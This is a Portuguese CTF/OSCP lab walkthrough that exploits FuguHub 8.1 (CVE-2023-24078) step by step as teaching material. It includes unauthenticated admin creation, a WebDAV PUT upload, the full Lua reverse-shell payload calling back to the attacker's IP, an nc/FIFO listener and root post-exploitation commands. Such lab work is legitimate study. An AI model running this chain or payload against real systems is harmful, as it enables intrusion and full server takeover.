---
tags: [ctf, walkthrough, didatico, fuguhub, cve-2023-24078, oscp]
alvo: 192.168.193.25
servico: FuguHub 8.1 (porta 8082)
cve: CVE-2023-24078
nivel: iniciante
status: comprometido (root)
---

# Walkthrough Didático — FuguHub 8.1 RCE (CVE-2023-24078)

> 🎯 **Objetivo deste documento:** explicar passo a passo, como se fosse a primeira vez, todo o raciocínio e os comandos usados para comprometer o host `192.168.193.25`. Não é um relatório para cliente — é material de estudo. Como não tiramos print da tela durante esta sessão, cada passo mostra o **comando executado** seguido da **saída real obtida**, no lugar da imagem. Além disso, cada comando vem com a **explicação parâmetro por parâmetro**, para você entender *como* o comando foi montado e não só copiá-lo de cor.
>
> 📂 **Exploit/payload e wordlists criados nesta exploração** estão em [`Artefatos/`](Artefatos/) (`rev.lsp`).

---

## Como usar este documento

Para cada etapa você vai encontrar:

- **O que fazer** — o comando em si
- **Como o comando foi montado** — quebra de cada flag/parâmetro usado
- **O que observar** — o que um humano deve prestar atenção na saída (isso é o que separa um iniciante de alguém experiente: saber *ler* a saída, não só rodar o comando)
- **Por quê** — a lógica por trás do passo, para você conseguir repetir o raciocínio em outro alvo diferente

---

## Fase 0 — Preparação (VPN)

### O que fazer

```bash
sudo openvpn --config ~/Downloads/universal.ovpn --daemon --log /tmp/vpn.log
ip addr show tun0 | grep "inet "
```

### Como o comando foi montado

| Parte | O que faz |
|---|---|
| `sudo` | Necessário porque o `openvpn` precisa de privilégios de root para criar a interface de rede virtual (`tun0`) e alterar rotas. |
| `openvpn` | Binário cliente OpenVPN. |
| `--config ~/Downloads/universal.ovpn` | Aponta para o arquivo de configuração fornecido pela OffSec, que já contém servidor, porta, certificados e chaves necessárias — você não precisa (nem deve) editar esse arquivo manualmente. |
| `--daemon` | Faz o OpenVPN rodar em segundo plano (background), devolvendo o terminal para você em vez de ficar "preso" no processo. |
| `--log /tmp/vpn.log` | Redireciona toda a saída de log para um arquivo, já que com `--daemon` você não vê mais a saída no terminal — sem isso, não teria como debugar se a conexão falhasse. |
| `ip addr show tun0` | Lista as informações da interface de rede `tun0` (a interface virtual criada pelo túnel VPN). |
| `grep "inet "` | Filtra apenas a linha que contém o endereço IPv4 atribuído (o espaço depois de `inet` evita pegar `inet6` por engano). |

### O que observar

Confirme que a interface `tun0` subiu e recebeu um IP (ex: `192.168.45.205/24`). Sem isso, nenhum pacote chega ao alvo — é o erro mais comum de quem está começando: sair rodando nmap sem verificar se a VPN está de pé.

---

## Fase 1 — Reconhecimento (Nmap)

### O que fazer

```bash
nmap -p8082 -sC -sV -Pn 192.168.193.25 -oN /tmp/nmap_fuguhub.txt
```

### Como o comando foi montado

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-p8082` | Restringe o scan a uma única porta (8082) | Como o objetivo do lab já informava que o FuguHub roda na 8082, não faz sentido escanear as 65535 portas de novo — economiza tempo. Em um alvo totalmente desconhecido, faríamos primeiro um `nmap -p- --min-rate=2000` para descobrir todas as portas abertas antes de partir para o scan detalhado. |
| `-sC` | Roda os scripts padrão do NSE (*Nmap Scripting Engine*), como `http-title`, `http-methods`, `http-webdav-scan` | É o que nos deu de graça as informações de "Allowed Methods" e o título da página — informação crucial que usamos mais adiante. |
| `-sV` | Ativa detecção de versão do serviço (*version detection*) | Foi o que revelou `BarracudaServer.com (Posix)` no header, nossa primeira pista de tecnologia. |
| `-Pn` | Pula a etapa de *host discovery* (ping) e assume que o host está ativo | Em labs/CTF é comum o ICMP estar bloqueado por firewall mesmo com o host up — sem essa flag o nmap poderia reportar o host como "down" e nem escanear as portas. |
| `-oN /tmp/nmap_fuguhub.txt` | Salva a saída em formato "normal" (texto legível) no arquivo indicado | Guardar a saída em `/tmp` permite revisar depois sem precisar rodar o scan de novo, e serve como evidência/registro do que foi encontrado. |

### Saída obtida

```
PORT     STATE SERVICE VERSION
8082/tcp open  http    Barracuda Embedded Web Server
|_http-server-header: BarracudaServer.com (Posix)
|_http-title: Home
| http-webdav-scan:
|   Allowed Methods: OPTIONS, GET, HEAD, PROPFIND, PATCH, POST, PUT, COPY, DELETE, MOVE, MKCOL, PROPFIND, PROPPATCH, LOCK, UNLOCK
|   Server Type: BarracudaServer.com (Posix)
| http-methods:
|_  Potentially risky methods: PROPFIND PATCH PUT COPY DELETE MOVE MKCOL PROPPATCH LOCK UNLOCK
```

### O que observar

1. **`Server: BarracudaServer.com`** — pista de tecnologia. FuguHub é construído em cima do Barracuda Embedded Web Server (Real Time Logic).
2. **`http-methods` mostrando PUT, MKCOL, DELETE, etc.** — significa **WebDAV habilitado**, ou seja, é possível escrever arquivos diretamente no servidor via HTTP (`PUT`), sem formulário de upload. **Guarde essa informação — ela decide o resultado final do ataque.**
3. Sempre que o nmap mostrar "Potentially risky methods", teste manualmente se esses métodos realmente estão liberados para o seu nível de acesso (às vezes exigem autenticação).

### Por quê

Antes de qualquer exploração, você precisa saber **o que está rodando** e **quais portas de entrada existem**. Rodar um exploit "às cegas" sem entender o serviço é receita para perder tempo.

---

## Fase 2 — Identificação manual do serviço

### O que fazer

```bash
curl -sI http://192.168.193.25:8082/
```

### Como o comando foi montado

| Parâmetro | O que faz |
|---|---|
| `-s` (*silent*) | Suprime a barra de progresso do curl, deixando a saída limpa — só o que importa aparece. |
| `-I` (*head*) | Faz uma requisição `HEAD` em vez de `GET`, trazendo **só os headers de resposta**, sem baixar o corpo da página. Mais rápido quando você só quer fingerprint do servidor. |
| `http://192.168.193.25:8082/` | URL alvo, na porta descoberta na Fase 1. |

### Saída obtida

```
HTTP/1.1 200 OK
Server: BarracudaServer.com (Posix)
Last-Modified: Fri, 19 Jul 2019 14:39:30 GMT
```

### O que observar

- **`Last-Modified` muito antigo (2019)** pode indicar versão desatualizada, boa candidata a ter CVE conhecido.
- Abra a página também no **navegador**, não só via curl — o navegador entrega contexto visual (logo, textos, menus) que o HTML puro às vezes esconde atrás de JavaScript.

### Por quê

Curl é rápido, mas o navegador dá contexto visual que às vezes entrega o nome do produto antes mesmo de pesquisar.

---

## Fase 3 — Buscar exploit conhecido (Searchsploit)

### O que fazer

```bash
searchsploit fuguhub
```

### Como o comando foi montado

| Parâmetro | O que faz |
|---|---|
| `searchsploit` | Ferramenta de busca offline na base local do Exploit-DB (vem pré-instalada no Kali). |
| `fuguhub` | Termo de busca — o nome do produto identificado nas fases anteriores. Quanto mais específico o termo (incluindo versão, se souber), mais preciso o resultado. |

### Saída obtida

```
Exploit Title                                |  Path
FuguHub 8.1 - Remote Code Execution          | multiple/webapps/51550.py
```

### Copiar e ler o exploit

```bash
searchsploit -m multiple/webapps/51550.py
cat 51550.py
```

| Parâmetro | O que faz |
|---|---|
| `-m` (*mirror/copy*) | Copia o arquivo do exploit (indicado pelo `Path` retornado na busca) para o diretório atual, prontinho para ler ou editar. Sem isso você teria que navegar manualmente até `/usr/share/exploitdb/...`. |

### O que observar

- O exploit já vem com o **CVE identificado**: `CVE-2023-24078`. Sempre anote o CVE — serve para pesquisar mais detalhes técnicos caso o script público não funcione de primeira.
- **Sempre leia o código antes de rodar.** Nunca execute um script de exploração sem entender o que ele faz.

**O que o código revelava (resumo da lógica):**

1. Acessa `/Config-Wizard/wizard/SetAdmin.lsp` para checar se já existe admin configurado.
2. Se não existir, cria um usuário admin via `POST` nessa mesma URL.
3. Faz login usando HTTP Digest/Basic Auth contra área protegida.
4. Acessa o file server da aplicação (`/fs/`) e tenta subir um `.lsp` malicioso com reverse shell em Lua.
5. Acessa o arquivo `.lsp` enviado via `GET`, disparando a execução Lua (motor *Lua Server Pages*, equivalente a `.php`/`.jsp`).

**Conceito importante:** `.lsp` é executado pelo motor Lua embutido no Barracuda Server, assim como `.php` é executado pelo PHP. Se você conseguir subir um `.lsp` para um diretório onde o servidor **executa** (não só serve como texto), você tem RCE.

---

## Fase 4 — Criar conta de administrador

### O que fazer

```bash
curl -s -X POST http://192.168.193.25:8082/Config-Wizard/wizard/SetAdmin.lsp \
  -d "email=admin@admin.com&user=admin&password=Password123!&recoverpassword=on"
```

### Como o comando foi montado

| Parâmetro | O que faz |
|---|---|
| `-s` | Modo silencioso, sem barra de progresso. |
| `-X POST` | Força o método HTTP `POST` (por padrão o curl usaria `GET`). É o método que a página espera para receber os dados do formulário de criação de conta. |
| `-d "campo1=valor1&campo2=valor2..."` | Envia dados no formato `application/x-www-form-urlencoded` — o mesmo formato que um `<form>` HTML tradicional manda. Cada par `campo=valor` corresponde a um `<input name="campo">` visto no HTML da página do wizard (`email`, `user`, `password`, `recoverpassword`). Usar `-d` já implica `-X POST` automaticamente, mas deixamos explícito para clareza. |
| `email=admin@admin.com` | Valor do campo de e-mail exigido pelo formulário (usado para "recuperação de senha", mesmo que não vamos usar essa função). |
| `user=admin` | Nome de usuário que escolhemos para a conta administradora. |
| `password=Password123!` | Senha escolhida — obedecendo a regra mínima de 6 caracteres vista no JavaScript da página (`password.length < 6` bloqueia senhas curtas). |
| `recoverpassword=on` | Valor de uma checkbox HTML (`checked="checked"` no formulário original) — em HTML, checkboxes marcadas enviam o valor `on` por padrão. |

### Saída obtida (trecho relevante)

```html
<title>Administrator Account Saved</title>
<h1>Administrator Account Saved</h1>
<p>You have successfully set the administrator account.</p>
```

### O que observar

- O título da resposta confirma que a conta foi criada. **Sempre confira o título/corpo da resposta, não só o status code HTTP** — muitas aplicações retornam `200 OK` mesmo quando a operação falhou por regra de negócio.
- No HTML de resposta havia um trecho de JavaScript revelando **como a própria aplicação faz login**:
  ```js
  onload = function() {login('admin','Password123!');}
  ```
  Isso indicava que o login real usa **HTTP Basic/Digest Auth** via `XMLHttpRequest`, e não um `POST` de formulário tradicional — mudando nossa abordagem em relação ao script original do exploit.

### Por quê

Ler o HTML de resposta com atenção (e não só confiar no exploit pronto) foi o que permitiu adaptar o ataque quando o comportamento do alvo era ligeiramente diferente do esperado pelo script público.

---

## Fase 5 — Login (adaptando o exploit para o alvo real)

O script original tentava logar via `POST` para `/rtl/protected/wfslinks.lsp` com `ba_username`/`ba_password`. **Isso não funcionou neste alvo.** A pista do JavaScript (Fase 4) indicava HTTP Basic Auth de verdade.

### O que fazer

```bash
curl -s --user admin:Password123! http://192.168.193.25:8082/rtl/protected/wfslinks.lsp
```

### Como o comando foi montado

| Parâmetro | O que faz |
|---|---|
| `-s` | Modo silencioso. |
| `--user admin:Password123!` | Instrui o curl a enviar automaticamente o header `Authorization` com as credenciais no formato **HTTP Basic Auth** (o curl codifica `usuario:senha` em Base64 e monta o header sozinho — você não precisa fazer isso manualmente). Se o servidor pedir Digest Auth em vez de Basic, o curl negocia automaticamente também, desde que o servidor aceite `--user` da mesma forma. |
| URL | O endpoint protegido que só retorna conteúdo válido para quem estiver autenticado — usado aqui como "teste" de que a credencial funciona. |

### Saída obtida (trecho)

```html
<title>Web-File-Server</title>
<tr><td><a href='/fs/'>/fs/</a></td><td>read - write</td></tr></table>
```

### O que observar

- `<title>Web-File-Server</title>` confirma login bem-sucedido (mesmo critério que o exploit original usa).
- A tabela mostra o caminho `/fs/` com permissão **"read - write"** — já sabemos de antemão que temos permissão de escrita nesse diretório.

### Por quê

**Lição principal desta fase:** exploits públicos são só um ponto de partida. Ambientes reais frequentemente têm pequenas diferenças de versão/configuração que quebram um script pronto. Saber ler a resposta HTTP e adaptar o método de autenticação manualmente é a habilidade que realmente importa.

---

## Fase 6 — Tentativa de upload no `/fs/` (e por que falhou)

### O que fazer

```bash
curl -s --user admin:Password123! -F "file=@/tmp/rev.lsp;filename=rev.lsp;type=application/octet-stream" \
  http://192.168.193.25:8082/fs/
```

### Como o comando foi montado

| Parâmetro | O que faz |
|---|---|
| `--user admin:Password123!` | Mesma autenticação Basic Auth da Fase 5, necessária porque o upload é uma área protegida. |
| `-F "campo=valor"` (*form*) | Ao contrário de `-d`, a flag `-F` monta a requisição no formato `multipart/form-data` — o formato usado por formulários HTML que têm `<input type="file">`. É obrigatório usar `-F` (e não `-d`) quando o servidor espera um upload de arquivo real, não apenas um campo de texto. |
| `file=@/tmp/rev.lsp` | O `@` antes do caminho diz ao curl "não mande a string `/tmp/rev.lsp`, mande o **conteúdo do arquivo** que está nesse caminho". Sem o `@`, o curl enviaria literalmente o texto `/tmp/rev.lsp` como valor do campo, e não o arquivo. |
| `;filename=rev.lsp` | Define o nome do arquivo que será enviado ao servidor (metadado da parte multipart) — é esse nome que vai aparecer salvo no servidor. |
| `;type=application/octet-stream` | Define o `Content-Type` daquela parte específica da requisição — aqui usamos um tipo genérico de "arquivo binário" para não levantar suspeita de filtros que bloqueiam certas extensões pelo Content-Type. |

### Saída obtida

```
ok
```

Upload aceito. Só que ao tentar disparar:

```bash
curl -s --user admin:Password123! http://192.168.193.25:8082/fs/rev.lsp
```

Este comando usa `GET` (o padrão do curl quando não se especifica `-X`), simplesmente buscando o arquivo recém enviado pela URL correspondente ao caminho de upload + nome do arquivo.

### Saída obtida

```html
<h2> Check ur nc listener on the port you put in <h2>
	<?lsp if request:method() == "GET" then ?>
		<?lsp
        local host, port = "192.168.45.205", 4444
        ...
```

### O que observar

**Aqui está o detalhe mais importante deste trecho:** o conteúdo do arquivo `.lsp` voltou **cru, como texto puro**, incluindo as tags `<?lsp ... ?>`. Se o código tivesse sido executado, você jamais veria a tag `<?lsp ?>` na resposta — veria o **resultado** da execução Lua. Isso mostra que `/fs/` (o WebDAV file server) **não interpreta `.lsp` como código**, só serve como arquivo estático.

### Por quê

Um script automatizado que só checa `if r.text == 'ok'` (como o exploit original faz) não perceberia esse problema — assumiria que o upload funcionou e seguiria adiante sem verificar se o conteúdo realmente foi executado. Só a leitura manual da resposta revelou a falha.

---

## Fase 7 — Explorando o WebDAV para escrever fora do `/fs/`

Voltando à Fase 1: o nmap já tinha revelado que o servidor aceita `PUT` (método WebDAV) na raiz do site, não só dentro do `/fs/`.

### O que fazer

```bash
curl -s --user admin:Password123! -X PUT --data-binary @/tmp/rev.lsp \
  http://192.168.193.25:8082/rev.lsp
```

### Como o comando foi montado

| Parâmetro | O que faz |
|---|---|
| `--user admin:Password123!` | Mesma autenticação. |
| `-X PUT` | Força o método HTTP `PUT`, que é o comando WebDAV para "criar/substituir este recurso com o conteúdo enviado" no caminho exato da URL — diferente do `POST` de upload de formulário, o `PUT` escreve o arquivo **diretamente no caminho especificado na URL** (`/rev.lsp`), sem depender de nenhuma lógica de aplicação de upload. |
| `--data-binary @/tmp/rev.lsp` | Envia o conteúdo bruto (binário) do arquivo como corpo da requisição, sem qualquer processamento ou codificação extra que o curl poderia aplicar com `-d` (que, por exemplo, remove quebras de linha por padrão). Para envio de arquivos via `PUT`, `--data-binary` é o correto porque preserva o conteúdo exatamente como está no disco. O `@` novamente indica "ler do arquivo". |
| `http://.../rev.lsp` | Note que a URL **já inclui o nome final do arquivo** (`rev.lsp`) — diferente do `-F` na Fase 6, onde o nome vinha do parâmetro `filename=` dentro do multipart. No WebDAV `PUT`, é a própria URL que determina onde e com que nome o arquivo será salvo. |

### Saída obtida

```html
<h2> Check ur nc listener on the port you put in <h2>
    Wrong request method, goodBye!
```

### O que observar

Repare que desta vez **a tag `<?lsp ?>` sumiu da resposta**, e apareceu a mensagem `"Wrong request method, goodBye!"` — exatamente o texto do bloco `else` do nosso próprio script Lua (porque fizemos um `PUT`, não um `GET`, e o script só executa o payload quando `request:method() == "GET"`). **Isso prova que desta vez o arquivo foi de fato interpretado como código Lua pelo servidor.**

### Por quê

A diferença entre a Fase 6 (falhou) e a Fase 7 (funcionou) é o **diretório de destino**. `/fs/` é apenas um compartilhamento de arquivos (WebDAV puro, sem execução). A raiz do site (`/`) é o *webroot* real da aplicação, onde o motor Lua Server Pages processa os arquivos `.lsp`. A vulnerabilidade real (CVE-2023-24078) é justamente permitir que um usuário autenticado escreva arquivos executáveis **fora** da área de upload pretendida, usando o método HTTP `PUT` do WebDAV — uma falha de controle de acesso / configuração incorreta de permissões por diretório.

---

## Fase 8 — Preparando o listener e disparando a reverse shell

### O payload (rev.lsp)

```lua
local host, port = "192.168.45.205", 4444
local socket = require("socket")
local tcp = socket.tcp()
local io = require("io")
tcp:connect(host, port)
while true do
    local cmd, status = tcp:receive()
    local f = io.popen(cmd, "r")
    local s = f:read("*a")
    f:close()
    tcp:send(s)
    if status == "closed" then break end
end
tcp:close()
```

**Como o payload foi montado, linha por linha:**

| Trecho | O que faz |
|---|---|
| `local host, port = "192.168.45.205", 4444` | Define o **IP e porta do atacante** (nosso `tun0`) — é para cá que o alvo vai se conectar de volta. Precisa ser um IP alcançável pelo alvo (por isso usamos o IP da VPN, não o `127.0.0.1`). |
| `require("socket")` | Importa a biblioteca de sockets do Lua (LuaSocket), já disponível no ambiente do FuguHub. |
| `tcp:connect(host, port)` | Abre a conexão TCP de saída do alvo até o nosso listener — esse é o próprio ato de "reverse shell" (o alvo inicia a conexão, driblando firewalls que só bloqueiam conexões de entrada). |
| `tcp:receive()` | Lê uma linha de texto vinda da nossa máquina através do socket — isso vai ser o **comando** que nós digitamos. |
| `io.popen(cmd, "r")` | Executa o comando recebido no shell do sistema operacional e abre um "arquivo" de leitura (`"r"`) para capturar a saída — equivalente a rodar `cmd` no terminal e capturar o `stdout`. |
| `f:read("*a")` | Lê **todo** o conteúdo da saída do comando (`"*a"` = *all*, do início ao fim). |
| `tcp:send(s)` | Envia a saída capturada de volta pela conexão TCP, para aparecer no nosso listener. |
| `while true ... end` | Loop infinito: recebe comando → executa → devolve resultado → repete, até a conexão ser fechada. |

O restante do payload (fora do bloco `<?lsp ?>`) é o HTML que envolve o código, necessário porque o motor do FuguHub espera um arquivo `.lsp` com essa estrutura (`if request:method() == "GET" then ... else ... end`), como visto no exploit original.

### Listener

```bash
nc -lnvp 4444
```

| Parâmetro | O que faz |
|---|---|
| `-l` (*listen*) | Coloca o netcat em modo servidor, esperando uma conexão chegar (em vez do modo padrão, que tenta se conectar em algo). |
| `-n` | Não resolve DNS/hostnames — só trabalha com IPs numéricos, o que deixa a conexão mais rápida (evita tentativas de resolução reversa desnecessárias). |
| `-v` (*verbose*) | Mostra mensagens informativas, como "listening on..." e "connect to... from...", essenciais para confirmar visualmente que a conexão chegou. |
| `-p 4444` | Define a porta local em que o netcat vai escutar — precisa ser a **mesma porta** definida dentro do payload Lua (`port = 4444`). |

### Disparo

```bash
curl -s --user admin:Password123! http://192.168.193.25:8082/rev.lsp
```

Um simples `GET` (padrão do curl) no arquivo que acabamos de gravar via `PUT` na Fase 7 — isso satisfaz a condição `request:method() == "GET"` do payload e dispara a execução do bloco de reverse shell.

### Saída obtida no listener

```
listening on [any] 4444 ...
connect to [192.168.45.205] from (UNKNOWN) [192.168.193.25] 54932
```

### O que observar

- O `curl` que dispara o `GET /rev.lsp` **fica travado/pendurado** — isso é esperado! O `while true do ... end` do payload mantém a conexão TCP aberta enquanto espera comandos. Se você não souber disso, pode achar que "não funcionou" e cancelar o curl (o que derrubaria a conexão).
- Sempre rode o comando de disparo **em background**, já que ele não retorna sozinho.

### Por quê

Entender o *porquê* de um comando travar é tão importante quanto saber rodá-lo. É comum iniciantes cancelarem um comando "que não terminou" e perderem a shell sem perceber que, na verdade, ela tinha funcionado.

---

## Fase 9 — Interagindo com a shell (via FIFO)

O payload Lua usado é simples: ele lê uma linha de comando do socket, executa via `io.popen`, e devolve o resultado. Ele **não é uma shell interativa de verdade** (tipo `bash -i`) — é só um protocolo de comando/resposta, então precisamos de um jeito de "digitar" comandos para o `nc` de forma persistente.

### Primeira tentativa (que falhou)

```bash
mkfifo /tmp/fugu_pipe
(cat /tmp/fugu_pipe; sleep 3600) | nc -lnvp 4444 > /tmp/fugu_shell.log
```

| Parte | O que faz |
|---|---|
| `mkfifo /tmp/fugu_pipe` | Cria um **named pipe** (FIFO) — um arquivo especial que funciona como um "cano": o que é escrito de um lado sai pelo outro, permitindo que dois comandos separados se comuniquem através de um caminho de arquivo. |
| `cat /tmp/fugu_pipe` | Lê continuamente qualquer coisa escrita no FIFO. |
| `; sleep 3600` | Mantém o subshell "vivo" por até 1 hora, tentando evitar que o bloco termine cedo demais. |
| `( ... ) \| nc ...` | Encadeia a saída do `cat` (tudo que escrevermos no FIFO) diretamente para a entrada padrão do `nc`, que por sua vez manda pela rede para o payload no alvo. |
| `> /tmp/fugu_shell.log` | Redireciona a saída recebida do alvo (resultado dos comandos) para um arquivo de log, que podemos ler com `cat` a qualquer momento. |

**Por que falhou:** funcionou **uma vez só**. Assim que qualquer processo escreve no FIFO e fecha a escrita (o que `echo "cmd" > pipe` faz automaticamente ao terminar), o `cat` do outro lado enxerga isso como **fim de arquivo (EOF)** e o processo `cat` **morre**. Depois disso, o FIFO fica sem ninguém lendo, e o próximo `echo` trava para sempre esperando um leitor.

### Solução

```bash
mkfifo /tmp/fugu_pipe
tail -f /tmp/fugu_pipe | nc -lnvp 4444 > /tmp/fugu_shell.log
```

| Parte | O que faz | Por que resolve o problema |
|---|---|---|
| `tail -f` (*follow*) | Ao contrário do `cat`, o `tail -f` **nunca encerra ao atingir EOF** — ele fica monitorando o arquivo indefinidamente, esperando novos dados aparecerem. | Isso significa que o FIFO sempre tem um leitor ativo, não importa quantas vezes fechemos a escrita de um `echo`. A conexão de leitura nunca "morre" entre um comando e outro. |

### Uso (mandar comandos)

```bash
echo "id; hostname; uname -a" > /tmp/fugu_pipe
cat /tmp/fugu_shell.log
```

| Parte | O que faz |
|---|---|
| `echo "id; hostname; uname -a"` | Monta uma linha de texto com três comandos separados por `;` (executados em sequência pelo shell do alvo dentro do `io.popen`). |
| `> /tmp/fugu_pipe` | Escreve essa linha no FIFO, que o `tail -f` está monitorando e repassando para o `nc`, que manda pela rede até o payload. |
| `cat /tmp/fugu_shell.log` | Lê o arquivo onde ficou registrada a resposta que voltou do alvo. |

### Saída obtida

```
uid=0(root) gid=0(root) groups=0(root)
debian
Linux debian 5.10.0-23-amd64 #1 SMP Debian 5.10.179-1 (2023-05-12) x86_64 GNU/Linux
```

### O que observar

- **`uid=0(root)`** — o serviço FuguHub estava rodando diretamente como root, então não foi necessária escalação de privilégio adicional neste lab.
- Ferramentas de linha de comando como `cat` têm comportamentos sutis (fecham em EOF) que podem quebrar silenciosamente um fluxo de automação. Sempre teste enviando **mais de um comando em sequência** para confirmar que a shell é persistente antes de seguir para a pós-exploração.

### Por quê

Isso é um exemplo real de troubleshooting: nem toda reverse shell se comporta como o clássico `bash -i >& /dev/tcp/...`. Entender o protocolo específico do payload (aqui, um loop de leitura/execução linha a linha) é necessário para manter uma sessão de comando utilizável.

---

## Fase 10 — Encontrando a flag (pós-exploração)

### O que fazer

```bash
echo "find /root /home /var/www /opt -iname '*flag*' 2>/dev/null; ls -la /root/" > /tmp/fugu_pipe
cat /tmp/fugu_shell.log
```

### Como o comando foi montado

| Parâmetro | O que faz |
|---|---|
| `find /root /home /var/www /opt` | Busca recursivamente dentro dessas quatro pastas — os locais mais prováveis onde um CTF/lab deixaria um arquivo de flag (diretório do usuário root, diretórios pessoais em `/home`, raiz de aplicações web, e `/opt` onde softwares de terceiros costumam ser instalados). |
| `-iname '*flag*'` | Busca por nome de arquivo (`-name`) de forma **case-insensitive** (o `i` antes de `name`), com wildcard `*flag*` — pega `flag.txt`, `FLAG`, `myFlag123`, etc., em qualquer posição do nome. |
| `2>/dev/null` | Redireciona o **stderr** (canal de erro, descritor `2`) para `/dev/null` (o "lixo" do sistema) — isso descarta mensagens como `Permission denied` que apareceriam para pastas que não temos acesso de leitura, deixando a saída limpa só com os resultados relevantes. |
| `; ls -la /root/` | Depois do `find`, listamos manualmente o conteúdo de `/root` com detalhes (`-l` = formato longo, mostrando permissões/dono/tamanho/data; `-a` = mostra também arquivos ocultos, que começam com `.`). |

### Saída obtida

```
total 32
drwx------  3 root root 4096 Jul  8 18:42 .
-rw-------  1 root root   73 Jun 15  2023 .bash_history
-rw-r--r--  1 root root  571 Apr 10  2021 .bashrc
-rw-r--r--  1 root root   21 Jun 14  2023 email4.txt
-rw-r--r--  1 root root   33 Jul  8 18:42 proof.txt
```

### O que observar

- A busca por `*flag*` **não encontrou nada relevante** (só arquivos de sistema em `/sys` e `/usr` contendo a palavra "flags" no nome, mas eram binários/kernel, não flags de CTF).
- O `ls -la` manual revelou um arquivo chamado **`proof.txt`**, com data de modificação **de hoje** (mesmo dia da exploração!) — forte indício de que é a flag gerada dinamicamente pelo lab.

**Lição:** buscar só por `*flag*` nem sempre é suficiente. Em muitos CTFs/labs o arquivo se chama `proof.txt`, `local.txt`, `root.txt`, `key.txt`, etc. Sempre complemente a busca automatizada com inspeção manual dos diretórios de cada usuário e do `/root`.

### Comando final

```bash
cat /root/proof.txt
```

### Saída obtida (a flag)

```
e03aa231bcf1d4778bddc7d9e4e6187a
```

---

## Cadeia de exploração — resumo visual

```
nmap (porta 8082, WebDAV habilitado)
   → identificar FuguHub via header/Server
   → searchsploit → CVE-2023-24078
   → ler exploit público (entender lógica, não só rodar)
   → criar conta admin (SetAdmin.lsp)
   → login via HTTP Basic Auth (--user)
   → tentar upload em /fs/ (-F multipart) → falha (arquivo servido cru, sem execução)
   → descobrir que webroot (/) aceita PUT via WebDAV e EXECUTA .lsp
   → PUT payload Lua reverse shell na raiz (--data-binary)
   → GET para disparar (conexão fica pendurada — comportamento esperado)
   → nc listener + FIFO (tail -f, não cat) para shell persistente
   → id confirma root direto (sem privesc necessário)
   → localizar /root/proof.txt manualmente
   → flag: e03aa231bcf1d4778bddc7d9e4e6187a
```

---

## Conceitos para revisar (glossário rápido)

| Termo | Explicação simples |
|---|---|
| **LSP (Lua Server Page)** | Arquivo `.lsp` interpretado no servidor, similar a `.php`/`.jsp`. Contém tags `<?lsp ... ?>` executadas em Lua. |
| **WebDAV** | Extensão do HTTP que permite operações de arquivo (upload, delete, mkdir) usando métodos como `PUT`, `MKCOL`, `DELETE`. |
| **HTTP Basic Auth** | Autenticação simples via header `Authorization: Basic base64(user:pass)`. No curl: `--user usuario:senha`. |
| **multipart/form-data** (`-F` no curl) | Formato de requisição usado quando um formulário HTML tem `<input type="file">`; permite enviar arquivos junto com outros campos de texto. |
| **Reverse Shell** | Ao invés de você se conectar no alvo, o alvo se conecta em você (`nc -lnvp PORTA` esperando a conexão). Contorna firewalls que só bloqueiam conexões de entrada. |
| **FIFO / Named Pipe** (`mkfifo`) | Arquivo especial que permite comunicação entre dois processos como se fosse um arquivo. Usado aqui para "digitar" comandos numa shell que não é interativa por padrão. |
| **EOF (End Of File)** | Sinal de "não há mais dados" — é o que faz o `cat` parar de ler; o `tail -f` ignora esse sinal e continua esperando. |
| **CVE** | Identificador público de uma vulnerabilidade catalogada (Common Vulnerabilities and Exposures). |
| **Privilege Escalation (privesc)** | Processo de ganhar mais privilégios depois do acesso inicial. Não foi necessário aqui pois o serviço já rodava como root. |

---

## O que um humano deveria SEMPRE observar (checklist)

- [ ] Ler headers HTTP completos (`Server`, `WWW-Authenticate`, etc.), não só o status code
- [ ] Ler o **título** e o **corpo** de respostas HTML, não confiar cegamente em `200 OK`
- [ ] Ler o exploit público **antes** de rodar (entender cada etapa e cada parâmetro usado)
- [ ] Testar se um upload realmente **executa** o payload, ou só o armazena como arquivo estático
- [ ] Verificar se há mais de um caminho de upload/escrita (WebDAV na raiz vs. área de upload da aplicação)
- [ ] Confirmar se uma conexão "travada" é esperada (payloads em loop) antes de cancelar
- [ ] Testar a shell obtida com **mais de um comando** antes de seguir em frente
- [ ] Procurar flags manualmente em `/root`, `/home/*`, além de buscas automatizadas por nome
